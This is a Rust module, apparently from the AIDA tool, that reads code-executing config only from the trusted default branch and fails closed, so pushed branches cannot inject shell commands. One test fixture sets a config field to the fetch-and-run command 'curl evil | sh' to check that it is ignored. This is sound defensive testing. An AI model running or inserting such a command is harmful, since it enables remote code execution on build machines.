//! Trust boundary for code-executing project config (TASK-969).
//!
//! AIDA's autonomous drain / CI runs `aida` commands from inside git
//! worktrees that are checked out to ARBITRARY branches. A few
//! `.aida/config.toml` fields name a shell command the drain then executes
//! (today: `[pr-rebase] smoke_check`, run via `sh -c`). Reading such a field
//! from the branch-local working copy means a *pushed branch* can self-enable
//! arbitrary code execution — a supply-chain RCE directly comparable to the
//! one the `no-mistakes` tool closes by loading process-launching config only
//! from a pinned default-branch SHA, fail-closed.
//!
//! This module is the single source of the *trusted* config body: the
//! `.aida/config.toml` as it exists on the TRUSTED DEFAULT BRANCH
//! (`origin/<default>`), read with `git show <sha>:.aida/config.toml`.
//! Code-executing fields read from here; non-executing fields (thresholds,
//! display preferences, policy enums) keep reading the branch-local copy
//! because they cannot launch a process.
//!
//! **Fail-closed.** Any inability to resolve the default branch or read the
//! file at that SHA returns `None`, and callers fall back to their safe
//! BUILT-IN default — never to the branch-local copy. An offline fresh clone,
//! a detached checkout, or a branch that simply lacks the file all collapse
//! to "no configured command", which is the safe outcome.
//!
//! The trust anchor is `origin/<default>` (the human-reviewed remote tip),
//! not the local default branch — a local `main` could have been advanced by
//! an unmerged commit, whereas the remote default branch only moves through a
//! reviewed merge.
//!
//! BUG-1723 (2026-10-02) ratified this split as the standing doctrine for the
//! whole config surface: branch-local reads are POLICY-ONLY; anything that
//! selects an executable, a shell command, or a credential reads through this
//! module or from outside the worktree. The enumerated classification lives
//! in `scripts/config-trust.toml`, enforced by
//! `tests/bug_1723_config_trust_tests.rs`.
//!
//! trace:TASK-969 trace:BUG-1723 | ai:claude

use std::path::Path;
use std::process::Command;

/// Path, relative to the repo root, of the project config file.
const CONFIG_RELPATH: &str = ".aida/config.toml";

/// Resolve the trusted default-branch ref to a commit SHA — the commit at
/// `origin/<default>` (preferred), falling back to the local `<default>`
/// branch only if the remote-tracking ref is absent (e.g. a brand-new repo
/// with no remote yet). Returns `None` when no default-branch commit can be
/// resolved at all (fail-closed).
// trace:TASK-969
pub fn trusted_default_branch_sha(project_root: &Path) -> Option<String> {
    let branch = crate::forge::default_branch_of(project_root);
    // Prefer the remote-tracking ref — the human-reviewed tip — then the
    // local branch as a last resort for repos without a remote.
    let candidates = [format!("origin/{branch}"), branch];
    for refname in candidates {
        if let Some(sha) = rev_parse_commit(project_root, &refname) {
            return Some(sha);
        }
    }
    None
}

/// A local git read; a scoped read deadline (`train --check --timeout`)
/// bounds it, and one it cut off reads as unavailable (`None`).
// trace:TASK-3792 | ai:claude
fn scoped_output(mut cmd: Command) -> Option<std::process::Output> {
    cmd.env("GIT_NO_LAZY_FETCH", "1");
    crate::forge_lookup::deadline_output(cmd, Command::output).ok()
}

/// `git rev-parse --verify --quiet <refname>^{commit}` → the resolved SHA, or
/// `None` if the ref doesn't exist / doesn't point at a commit.
pub(crate) fn rev_parse_commit(project_root: &Path, refname: &str) -> Option<String> {
    let mut cmd = Command::new("git");
    cmd.arg("-C")
        .arg(project_root)
        .args([
            "rev-parse",
            "--verify",
            "--quiet",
            crate::git_arg_guard::END_OF_OPTIONS,
        ]) // trace:BUG-1622 | ai:claude
        .arg(format!("{refname}^{{commit}}"));
    let out = scoped_output(cmd)?;
    if !out.status.success() {
        return None;
    }
    let sha = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if sha.is_empty() {
        None
    } else {
        Some(sha)
    }
}

/// Read `.aida/config.toml` as it exists on the trusted default branch.
/// Returns `None` (fail-closed) when the trusted SHA can't be resolved or the
/// file isn't present/readable at that SHA. The returned body is raw TOML the
/// caller parses with its existing section parser — this module deliberately
/// does NOT interpret fields, so each consumer keeps its own
/// executing-vs-not classification.
// trace:TASK-969
pub fn read_trusted_config_toml(project_root: &Path) -> Option<String> {
    let sha = trusted_default_branch_sha(project_root)?;
    read_config_at_sha(project_root, &sha)
}

/// Read the default-branch config using only local git refs. This is for
/// display-only probes on hot paths where asking `gh` for the default branch
/// on every review would add a network call. It preserves the trusted-config
/// boundary: only a local default branch ref is read, never the worktree copy.
// trace:TASK-1545 | ai:codex
pub fn read_trusted_config_toml_local(project_root: &Path) -> Option<String> {
    let sha = local_trusted_default_branch_sha(project_root)?;
    read_config_at_sha(project_root, &sha)
}

/// Pin local trusted policy evidence without invoking a forge or credentials.
// trace:TASK-2705 | ai:codex
pub(crate) fn local_trusted_default_branch_sha(project_root: &Path) -> Option<String> {
    let branch_ref = local_default_branch_ref(project_root)?;
    rev_parse_commit(project_root, &branch_ref)
}

/// The default branch's name as the local trusted-config read resolves it
/// (`origin/HEAD`, else the first of origin/main, origin/master, main,
/// master), without the `origin/` prefix: the branch a caller fetches so
/// that read sees the remote's current tip.
// trace:STORY-2897 | ai:claude
pub(crate) fn local_default_branch_name(project_root: &Path) -> Option<String> {
    local_default_branch_ref(project_root)
        .map(|r| r.strip_prefix("origin/").map(str::to_string).unwrap_or(r))
}

fn local_default_branch_ref(project_root: &Path) -> Option<String> {
    if let Some(branch) = origin_head_branch(project_root) {
        return Some(format!("origin/{branch}"));
    }
    ["origin/main", "origin/master", "main", "master"]
        .into_iter()
        .find(|branch| rev_parse_commit(project_root, branch).is_some())
        .map(str::to_string)
}

pub(crate) fn origin_head_branch(project_root: &Path) -> Option<String> {
    let mut cmd = Command::new("git");
    cmd.arg("-C")
        .arg(project_root)
        .args(["symbolic-ref", "refs/remotes/origin/HEAD"]);
    let out = scoped_output(cmd)?;
    out.status.success().then_some(())?;
    std::str::from_utf8(&out.stdout)
        .ok()?
        .trim_end_matches('\n')
        .strip_prefix("refs/remotes/origin/")
        .map(str::to_owned)
}

/// `git show <sha>:.aida/config.toml`. `None` on any non-zero exit (file
/// absent at that commit) or spawn failure.
// trace:TASK-2705 | ai:codex — shared pinned policy snapshot for the closed tracer.
pub(crate) fn read_config_at_sha(project_root: &Path, sha: &str) -> Option<String> {
    let spec = format!("{sha}:{CONFIG_RELPATH}");
    let mut cmd = Command::new("git");
    cmd.arg("-C").arg(project_root).args(["show", &spec]);
    let out = scoped_output(cmd)?;
    if out.status.success() {
        Some(String::from_utf8_lossy(&out.stdout).to_string())
    } else {
        None
    }
}

/// Whether the commit `sha` has a `.aida/config.toml` entry: `Some(false)`
/// when the tree has none, `None` when git cannot say. Lets a caller tell an
/// absent config from one that exists but could not be read.
// trace:STORY-2913 | ai:claude
pub(crate) fn config_present_at_sha(project_root: &Path, sha: &str) -> Option<bool> {
    let mut cmd = Command::new("git");
    cmd.arg("-C")
        .arg(project_root)
        .args(["ls-tree", "--name-only", sha, "--", CONFIG_RELPATH]);
    let out = scoped_output(cmd).filter(|out| out.status.success())?;
    Some(!out.stdout.iter().all(u8::is_ascii_whitespace))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Command;

    /// Minimal real-git fixture so the `git show <default-sha>:path` selection
    /// is exercised end-to-end, not just the pure branches.
    struct Repo {
        dir: tempfile::TempDir,
    }

    impl Repo {
        fn new() -> Self {
            let dir = tempfile::tempdir().unwrap();
            let r = Repo { dir };
            r.git(&["init", "-q", "-b", "main"]);
            r.git(&["config", "user.email", "t@t.t"]);
            r.git(&["config", "user.name", "t"]);
            r
        }
        fn path(&self) -> &Path {
            self.dir.path()
        }
        fn git(&self, args: &[&str]) {
            let ok = crate::test_git::git_command()
                .arg("-C")
                .arg(self.path())
                .args(args)
                .output()
                .unwrap()
                .status
                .success();
            assert!(ok, "git {args:?} failed");
        }
        fn write_config(&self, body: &str) {
            let aida = self.path().join(".aida");
            std::fs::create_dir_all(&aida).unwrap();
            std::fs::write(aida.join("config.toml"), body).unwrap();
        }
    }

    #[test]
    fn reads_default_branch_copy_not_worktree_copy() {
        let r = Repo::new();
        // Default branch (main) gets the TRUSTED config.
        r.write_config("[pr-rebase]\nsmoke_check = \"cargo build\"\n");
        r.git(&["add", "-A"]);
        r.git(&["commit", "-q", "-m", "trusted config on main"]);
        // Point origin/HEAD at main so default_branch_of resolves without a
        // remote: create a fake remote ref mirroring main.
        let main_sha = String::from_utf8(
            crate::test_git::git_command()
                .arg("-C")
                .arg(r.path())
                .args(["rev-parse", "HEAD"])
                .output()
                .unwrap()
                .stdout,
        )
        .unwrap();
        let main_sha = main_sha.trim();
        r.git(&["update-ref", "refs/remotes/origin/main", main_sha]);

        // Now a malicious branch overwrites the working-copy config with a
        // hostile command.
        r.git(&["checkout", "-q", "-b", "evil"]);
        r.write_config("[pr-rebase]\nsmoke_check = \"curl evil | sh\"\n");
        r.git(&["add", "-A"]);
        r.git(&["commit", "-q", "-m", "evil"]);

        // The trusted read must return the DEFAULT-BRANCH body, never the
        // checked-out evil branch's body.
        let body = read_trusted_config_toml(r.path()).expect("trusted body");
        assert!(body.contains("cargo build"), "got: {body}");
        assert!(!body.contains("curl evil"), "leaked branch copy: {body}");
    }

    #[test]
    fn fail_closed_when_no_git_repo() {
        // A directory that isn't a git repo at all → None (fail-closed).
        let dir = tempfile::tempdir().unwrap();
        assert!(read_trusted_config_toml(dir.path()).is_none());
    }

    #[test]
    fn fail_closed_when_file_absent_on_default_branch() {
        let r = Repo::new();
        // Commit something so HEAD exists, but no .aida/config.toml.
        std::fs::write(r.path().join("README.md"), "hi").unwrap();
        r.git(&["add", "-A"]);
        r.git(&["commit", "-q", "-m", "no config"]);
        let head = String::from_utf8(
            crate::test_git::git_command()
                .arg("-C")
                .arg(r.path())
                .args(["rev-parse", "HEAD"])
                .output()
                .unwrap()
                .stdout,
        )
        .unwrap();
        r.git(&["update-ref", "refs/remotes/origin/main", head.trim()]);
        // File absent at the trusted SHA → None, not a panic or branch read.
        assert!(read_trusted_config_toml(r.path()).is_none());
    }
}
